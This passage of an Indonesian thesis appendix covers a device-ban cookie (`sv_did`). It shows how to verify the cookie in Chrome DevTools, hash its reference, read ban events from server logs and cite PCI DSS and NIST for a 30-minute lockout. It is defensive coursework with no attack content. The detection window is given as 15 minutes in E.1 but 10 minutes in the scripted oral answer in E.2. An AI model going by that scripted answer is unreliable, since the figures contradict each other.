| **SameSite = Lax** | Browser membatasi pengiriman cookie pada sebagian permintaan lintas situs. |
| **Expires / Max-Age** | Kode menetapkan masa simpan cookie 30 hari. Masa berlaku **ban** tersimpan terpisah pada catatan penalti aplikasi. |

Jika barisnya belum ada, periksa bahwa domain yang dipilih sama dengan alamat di browser, halaman utama berhasil dimuat, dan cookie situs diizinkan. Muat ulang sekali sambil DevTools terbuka. Jika masih tidak ada, cek apakah deployment menerbitkan cookie perangkat dan apakah kuncinya tersedia. Jangan menampilkan nilai kunci. [Kode cookie](src/lib/device-id.ts) · [Atribut cookie pada middleware](src/middleware.ts)

### C.2 Memastikan cookie disertakan pada permintaan HTTP

1. Dengan halaman yang sama terbuka, pindah ke tab **Network** dan muat ulang halaman.
2. Pilih baris permintaan **Document** untuk situs sendiri. Abaikan permintaan foto, font, atau domain luar.
3. Buka **Headers → General** untuk melihat **Request URL** dan **Status Code**. Untuk membuktikan cookie dikirim, lihat tab **Cookies → Request Cookies** atau **Headers → Request Headers → Cookie**, lalu cari nama `sv_did`.
4. Catat status HTTP dan waktu. Jika terlihat `x-request-id` di **Response Headers**, simpan untuk pencocokan log. Jika DevTools menampilkan **Remote Address**, itu alamat tujuan yang dihubungi browser. IP sumber penguji diambil dari log layanan yang melihat permintaan tersebut.
5. Screenshot cukup memperlihatkan nama cookie dan status. Sensor isi header `Cookie`, `Set-Cookie`, dan token. Hindari melampirkan ekspor Network mentah.

Panel **Application** menunjukkan apa yang disimpan. Panel **Network** menunjukkan apa yang dikirim pada permintaan tertentu. [Dokumentasi Chrome DevTools — Network](https://developer.chrome.com/docs/devtools/network/reference/)

### C.3 Membandingkan profil dan alamat jaringan

- **Pembanding profil.** Dalam kondisi uji normal, buka URL yang sama di Chrome dan di profil uji kedua atau Firefox. Di tiap profil, periksa cookie dengan DevTools masing-masing (Firefox memakai **Storage → Cookies**). Catat “A” dan “B” jika nilainya berbeda. Muat ulang di profil A untuk menunjukkan ID yang tetap. Browser bisa memiliki User-Agent berbeda, tetapi aplikasi mencatat User-Agent sebagai metadata.
- **Pembanding IP.** Kalau penelitian punya dua jalur jaringan uji yang disetujui, gunakan kunjungan normal dari **profil Chrome dan URL yang sama** pada kedua kondisi. Bandingkan `sv_did` secara lokal dan cocokkan IP yang terlihat di log server pada waktu yang sesuai. Nyatakan perangkat stabil dan IP berubah hanya jika bukti keduanya ada. Uji ini menunjukkan cookie bertahan ketika IP berubah. Untuk membuktikan **penolakan oleh aplikasi**, lanjutkan dengan bukti penalti pada Lampiran D.

**Kalimat untuk dosen:** “Saya melihat cookie `sv_did` yang disimpan di Chrome dan membuktikan bahwa cookie itu dikirim lagi saat halaman dibuka. Profil lain punya penyimpanan sendiri. Jadi istilah *device ban* di penelitian saya merujuk pada identitas profil yang diterbitkan aplikasi.”

---

## Lampiran D — Prosedur bukti identitas (IP, cookie, dan log server)

Tujuannya menghubungkan **cookie di Chrome → referensi perangkat di server → penolakan yang terlihat di dashboard**. Pakai data pengujian terdahulu yang tercatat, atau gunakan halaman biasa pada lingkungan uji dengan penalti aktif untuk profil penguji yang sudah disiapkan. Sediakan sesi admin terpisah untuk membaca dashboard.

### D.1 Tentukan baris bukti yang akan dicocokkan

1. Buat satu ID uji, misalnya `ID-BROWSER-01`, dan catat waktu pengamatan, domain, serta profil uji.
2. Pada panel **Network**, catat status HTTP dari halaman milik aplikasi. Untuk penolakan ban profil, catat pesan **“Akses perangkat ini dibatasi sementara”** dan `request_id` dari body JSON bila tersedia. Buka **Response** pada request terpilih untuk melihat body. Jika ID dari header berbeda atau header tidak tersedia, utamakan ID pada body penolakan aplikasi untuk mencari event terkait.
3. Cocokkan permintaan itu dengan log aplikasi, termasuk `device_ref`. Kalau hanya terlihat 403, periksa sumber penolakannya terlebih dulu. Nginx dan aplikasi sama-sama bisa menghasilkan 403.

### D.2 Opsional: hitung referensi cookie di Windows

Pakai langkah ini jika ingin membuktikan bahwa referensi server berasal dari cookie yang sedang terlihat di Chrome. Dari nilai cookie milik **profil uji sendiri**, ambil UUID lengkap **sebelum tanda titik**. Jalankan PowerShell di laptop Windows dan masukkan bagian tersebut ketika diminta. Simpan hasil referensi 12 karakter saja.

```powershell
$deviceUuid = (Read-Host 'UUID uji sebelum titik').Trim()
$referenceInput = [Text.Encoding]::UTF8.GetBytes("ref:$deviceUuid")
$referenceHasher = [Security.Cryptography.SHA256]::Create()
$referenceHex = [BitConverter]::ToString($referenceHasher.ComputeHash($referenceInput)).Replace('-', '').ToLowerInvariant()
$referenceHex.Substring(0, 12)
$referenceHasher.Dispose()
```

Kode aplikasi memakai cara yang sama: ambil 12 karakter heksadesimal pertama dari SHA-256 atas teks `ref:` yang diikuti UUID. Referensi ini membantu menghubungkan bukti tanpa menyalin nilai cookie bertanda tangan ke laporan. [Fungsi `deviceReference`](src/lib/device-id.ts#L71)

### D.3 Cari bukti penolakan di log EC2 App

Di EC2 App, perintah baca di bawah menampilkan field yang diperlukan saja. Ia memfilter kejadian ban profil dan penolakan karena ban. Cocokkan **waktu**, `request_id`, dan `device_ref` dari baris yang relevan.

```bash
cd ~/ecommerce-security
sudo python3 - <<'PY'
import json
from collections import deque

events = deque(maxlen=25)
with open("runtime-logs/security_events.log", encoding="utf-8") as log:
    for row in log:
        try:
            event = json.loads(row)
        except ValueError:
            continue
        if event.get("event_type") in {"device_banned", "banned_device_request"}:
            events.append(event)

for event in events:
    for key in ("created_at", "event_type", "ip_address", "device_ref", "request_id"):
        print(f"{key}={event.get(key, '-')}", end="  ")
    print()
PY
```

- **`device_banned`** menunjukkan aplikasi mencatat penalti profil. **`banned_device_request`** menunjukkan aplikasi menolak request karena menemukan penalti aktif. Cocokkan referensinya pada kedua baris. ID request masing-masing kejadian bisa berbeda.
- **Referensi sama dan IP berbeda** pada kedua catatan mendukung kesimpulan bahwa server mengaitkan request dengan profil yang sama meskipun IP yang diamati berubah. Jika IP sama, bukti hanya menunjukkan ban profil untuk pengamatan itu.
- Log penolakan profil punya jeda pencatatan per profil. Beberapa refresh bisa menambah hit di dashboard tanpa menghasilkan baris baru untuk setiap refresh. Jika catatan yang dibutuhkan belum ada atau request berhenti di Nginx, tandai bagian tersebut sebagai **belum terverifikasi** dan pakai bukti yang dapat dicocokkan. [Pemeriksaan pada middleware](src/middleware.ts#L148) · [Pencatatan security event](src/lib/security.ts#L165)

### D.4 Cocokkan dengan dashboard admin

1. Buka **Device & Akun Ban**. Pada daftar aktif, cari baris jenis **Perangkat**.
2. Cocokkan kolom **Referensi** dengan `device_ref` dari log. Kalau ban sudah berakhir, cek **Riwayat** dan gunakan log untuk menyusun urutan waktunya.
3. Catat **IP Awal**, **IP Terakhir Ditolak**, dan **Sisa** saat ban aktif. Jika muncul teks **“IP berubah — kemungkinan VPN”**, dashboard melihat dua IP yang berbeda. Penyebab perubahan IP hanya diketahui dari kondisi eksperimen yang dicatat penguji.
4. Buka **IP Response** untuk melihat tindakan terhadap alamat IP. **Device & Akun Ban** menyimpan penalti profil atau akun. Cocokkan waktu, IP, referensi, dan sumber 403 sebelum menjelaskan lapis mana yang menolak request.

### D.5 Susun bukti untuk skripsi

| Bukti | Yang dicatat | Klaim yang didukung |
|---|---|---|
| Gambar A. Chrome → Application | Nama `sv_did` dan atributnya. Nilai disensor. | Profil menyimpan cookie aplikasi. |
| Gambar B. Chrome → Network | Nama cookie pada request, URL, status, dan ID request bila tersedia. | Browser mengirim cookie pada permintaan yang diamati. |
| Gambar C. Log EC2 App | Waktu, jenis event, IP berlabel A/B, `device_ref`, dan `request_id`. | Aplikasi mengenali profil dan mencatat keputusan penolakan. |
| Gambar D. Dashboard | Referensi, jenis penalti, IP awal/terakhir, dan durasi yang terlihat. | Admin bisa menelusuri status penalti yang sama. |

| Test ID | Profil | IP yang dilihat server | Referensi perangkat | HTTP / request ID | Sumber penolakan | Bukti |
|---|---|---|---|---|---|---|
| `ID-BROWSER-01` | A | Isi dari log | Isi dari log | Isi hasil ukur | Isi dari log dan respons | Gambar A–D |

**Kalimat untuk dosen:** “Cookie menunjukkan identitas profil, lalu `device_ref` menghubungkan profil itu ke log dan dashboard. Dalam hasil yang menunjukkan IP berbeda tetapi referensi sama, penolakan dari aplikasi mendukung kesimpulan bahwa ban tetap berlaku pada profil itu. Identitas orang atau perangkat fisik tidak dapat disimpulkan dari referensi ini.”

---

## Lampiran E — Jawaban "kenapa blokir 30 menit", beserta bukti rujukannya

### E.1 Intinya dalam tiga kalimat

1. **Ada acuan resmi:** PCI DSS v4.0.1 Requirement 8.3.4 menetapkan penguncian setelah paling banyak 10 percobaan gagal, dengan durasi kunci minimal 30 menit.
2. **Tapi standar itu tidak berlaku langsung** untuk sistem ini: Requirement 8 mengatur akun pengguna sistem (karyawan, administrator, pihak ketiga) dan dokumennya menyatakan tidak berlaku untuk akun konsumen. Jadi angka 30 menit dipakai sebagai **acuan praktik**, bukan kewajiban.
3. **Alasan lain yang berdiri sendiri:** blokir harus lebih lama dari jendela deteksi 15 menit, dan blokir berakhir sendiri sehingga salah blokir tidak permanen. Angka 30 menit adalah **keputusan kebijakan** yang dievaluasi di Bab 4.

### E.2 Jawaban lisan untuk dosen

> "Saya memilih 30 menit dengan tiga landasan. Pertama, acuan praktik: PCI DSS versi 4.0.1 Requirement 8.3.4 di halaman 189 menyebut penguncian minimal 30 menit setelah paling banyak 10 percobaan gagal. Saya memakainya sebagai acuan, bukan kewajiban, karena standar itu untuk akun pengguna sistem dan dokumennya menyatakan tidak berlaku untuk akun konsumen, dan data kartu di sistem saya ditangani Midtrans. Kedua, jendela deteksi saya 10 menit, jadi blokir harus lebih lama supaya penyerang tidak bisa kembali sebelum hitungannya habis. Ketiga, blokirnya berakhir sendiri, jadi kalau ada pengguna sah yang salah terblokir, dia tidak terkunci selamanya. Blokir permanen saya serahkan ke keputusan admin, karena IP bukan identitas yang tetap. Angka ini keputusan kebijakan, dan saya evaluasi hasilnya di Bab 4."

**Jika dosen bertanya "apakah 8.3.4 berlaku untuk pelanggan tokomu?"**
> "Tidak langsung. Di halaman 175 dokumen yang sama, Requirement 8 dinyatakan tidak berlaku untuk akun konsumen. Yang paling dekat dengan sistem saya adalah login admin. Untuk sumber serangan seperti IP dan perangkat, saya mengadaptasi prinsipnya, jadi saya menyebutnya acuan praktik."

**Jika dosen bertanya "kenapa tidak 10 menit atau 1 jam?"**
> "Sepuluh menit di bawah batas minimal yang disebut standar dan efek jeranya rendah. Satu jam atau lebih menambah risiko pengguna sah ikut terkunci. Karena itu blokir IP, perangkat, dan akun sama-sama 30 menit; pelaku yang mengulang akan terdeteksi dan dibatasi lagi."

### E.3 Bukti rujukan dan cara menampilkannya

Rujukan di bawah sudah dibaca dari dokumen aslinya (PDF PCI DSS v4.0.1 pada 22 November 2026, dan halaman NIST pada tanggal yang sama). Nomor halaman PCI mengikuti **nomor tercetak** di dokumen; pada penampil PDF nomornya 4 lebih besar.

| Yang dibuktikan | Rujukan | Lokasi | Isi singkat | Cara menampilkan bukti |
|---|---|---|---|---|
| Durasi kunci minimal 30 menit | PCI DSS v4.0.1, Requirement 8.3.4 | Hlm. 189 (PDF hlm. 193) | Kunci user ID setelah paling banyak 10 percobaan gagal. Durasi kunci "minimum of 30 minutes or until the user's identity is confirmed" | Screenshot baris 8.3.4 (kolom Requirements dan Purpose) lengkap dengan footer halaman |
| Standar tidak berlaku untuk akun konsumen | PCI DSS v4.0.1, catatan awal Requirement 8 | Hlm. 175 (PDF hlm. 179) | Catatan lingkup menyatakan persyaratan ini tidak berlaku untuk akun yang dipakai konsumen (pemegang kartu) | Screenshot paragraf catatan di bagian bawah halaman |
| Standar ditujukan untuk siapa | PCI DSS v4.0.1, bagian 2 *PCI DSS Applicability Information* | Hlm. 4 (PDF hlm. 8) | Berlaku bagi entitas yang menyimpan, memproses, atau mengirim data kartu. Kewajiban kepatuhan ditentukan merek pembayaran dan acquirer | Screenshot dua paragraf pertama |
| Deteksi perubahan file (uji FIM) | PCI DSS v4.0.1, Requirement 11.5.2 | Hlm. 286 (PDF hlm. 290) | Mekanisme deteksi perubahan (contoh FIM) memberi peringatan atas perubahan tanpa izin pada file penting | Screenshot baris 11.5.2 |
| Waktu tunggu yang bertambah, batas percobaan gagal | NIST SP 800-63B-4, bagian 3.2.2 *Rate Limiting (Throttling)* | pages.nist.gov/800-63-4/sp800-63b.html | Batas atas 100 percobaan gagal berturut-turut per akun. Teknik tambahan yang disebut: tantangan anti-bot, waktu tunggu yang bertambah (contoh 30 detik sampai 1 jam), dan penilaian risiko berbasis IP atau metadata browser | Screenshot bagian 3.2.2 beserta alamat halaman dan tanggal akses |
| Jendela deteksi 15 menit | Microsoft Learn, "Reset account lockout counter after" (Windows security baseline) | Terverifikasi | Baseline merekomendasikan 15 menit; jendela hitung harus ≤ lama penguncian | Dipakai di naskah. Halaman terakhir diperbarui 2018, jadi tanyakan dosen soal aturan referensi maksimal 5 tahun |
| Tiga parameter penguncian | OWASP Authentication Cheat Sheet, bagian Account Lockout | Terverifikasi | *Lockout threshold*, *observation window*, *lockout duration*; tanpa angka | Dipakai di naskah sebagai dasar konsep |
| Bawaan Fail2ban 5 percobaan dalam 10 menit | `jail.conf` Fail2ban (`findtime = 10m`, `maxretry = 5`, `bantime = 10m`) | Terverifikasi | Nilai bawaan perangkat lunak, bukan standar | Tidak dipakai sebagai landasan |

**Cara mengambil screenshot bukti dari PDF:**
1. Buka PDF `PCI-DSS-v4_0_1.pdf`, pergi ke halaman PDF 193 (ketik nomor halaman di penampil).
2. Perbesar sampai baris **8.3.4** terbaca jelas, lalu screenshot **termasuk footer** ("v4.0.1, June 2024" dan nomor halaman).
3. Ulangi untuk halaman PDF 179 (catatan lingkup) dan, bila perlu, halaman PDF 8 dan 290.
4. Beri keterangan gambar, misalnya: *Gambar X. Requirement 8.3.4 PCI DSS v4.0.1 (PCI SSC, 2024, hlm. 189).*

### E.4 Cara mengutip di skripsi

- **Kutip pendek, jangan menyalin bagian panjang.** Cukup satu frasa kunci (mis. durasi minimal 30 menit atau sampai identitas dikonfirmasi) dalam tanda kutip, lalu jelaskan dengan kalimat sendiri. Salin kalimat aslinya dari PDF, jangan dari tulisan saya.
- Selalu sertakan **versi dan halaman**: "PCI DSS v4.0.1, Requirement 8.3.4, hlm. 189".
- **Jangan menyimpan PDF atau gambar halamannya di repository GitHub**; dokumennya berhak cipta. Simpan di folder pribadi dan pakai screenshot seperlunya sebagai bukti di skripsi dengan keterangan sumber.

**Contoh entri daftar pustaka** (sesuaikan dengan format institusi Anda, lengkapi dari halaman sampul dokumen):
- PCI Security Standards Council. (2024). *Payment Card Industry Data Security Standard: Requirements and Testing Procedures, Version 4.0.1.* PCI Security Standards Council.
- National Institute of Standards and Technology. (tahun terbit dari halaman sampul). *NIST Special Publication 800-63B-4: Digital Identity Guidelines, Authentication and Authenticator Management.* Diakses 22 November 2026 dari https://pages.nist.gov/800-63-4/sp800-63b.html (lengkapi nama penulis dari halaman sampul).

---

## Lampiran F — Perbandingan Wazuh aktif dan nonaktif

Isi lampiran ini sudah dipindahkan dan dilengkapi menjadi bagian **[Wazuh Dimatikan (S01–S10)](#wazuh-dimatikan-s01s10)** di Bagian 4.
